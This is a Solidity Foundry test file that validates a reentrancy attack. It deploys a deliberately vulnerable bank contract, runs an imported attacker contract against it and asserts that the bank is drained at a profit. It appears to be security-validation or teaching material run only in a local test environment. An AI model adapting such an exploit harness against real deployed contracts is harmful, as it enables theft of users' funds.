// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import {Test} from "forge-std/Test.sol";
import {console} from "forge-std/console.sol";
import {VulnerableBank, ReentrancyAttacker} from "../src/VulnerableBank.sol";

/**
 * PoA - Reentrancy Attack Validation (Working Version)
 * Target: 0xDEADBEEF00000000000000000000000000000001
 * Vulnerability: Standard Reentrancy
 */
contract ReentrancyPoAWorking is Test {
    VulnerableBank public target;
    ReentrancyAttacker public attacker;
    
    address constant ATTACKER_ADDR = address(0xDEAD);
    uint256 constant ATTACK_AMOUNT = 1 ether;
    
    function setUp() public {
        // Deploy target contract
        target = new VulnerableBank();
        console.log("Target deployed:", address(target));
        
        // Fund target contract
        vm.deal(address(target), 10 ether);
        
        // Deploy attacker contract
        attacker = new ReentrancyAttacker(address(target));
        console.log("Attacker deployed:", address(attacker));
        
        // Fund attacker address
        vm.deal(ATTACKER_ADDR, 2 ether);
        
        console.log("=== Setup Complete ===");
        console.log("Target balance:", address(target).balance);
        console.log("Attacker balance:", ATTACKER_ADDR.balance);
    }
    
    function testExploit() public {
        vm.startPrank(ATTACKER_ADDR);
        
        uint256 balanceBefore = ATTACKER_ADDR.balance;
        uint256 targetBalanceBefore = address(target).balance;
        
        console.log("");
        console.log("=== Before Attack ===");
        console.log("Attacker balance:", balanceBefore);
        console.log("Target balance:", targetBalanceBefore);
        
        // Execute attack
        attacker.attack{value: ATTACK_AMOUNT}();
        
        // Withdraw profit
        attacker.withdraw();
        
        uint256 balanceAfter = ATTACKER_ADDR.balance;
        uint256 targetBalanceAfter = address(target).balance;
        
        console.log("");
        console.log("=== After Attack ===");
        console.log("Attacker balance:", balanceAfter);
        console.log("Target balance:", targetBalanceAfter);
        
        uint256 profit = balanceAfter - balanceBefore;
        console.log("");
        console.log("=== Profit ===");
        console.log("Profit:", profit);
        
        // Verify attack success
        assertGt(profit, 0, "Attack failed: no profit");
        assertLt(targetBalanceAfter, targetBalanceBefore, "Target balance not drained");
        
        console.log("");
        console.log("Attack successful!");
        
        vm.stopPrank();
    }
}
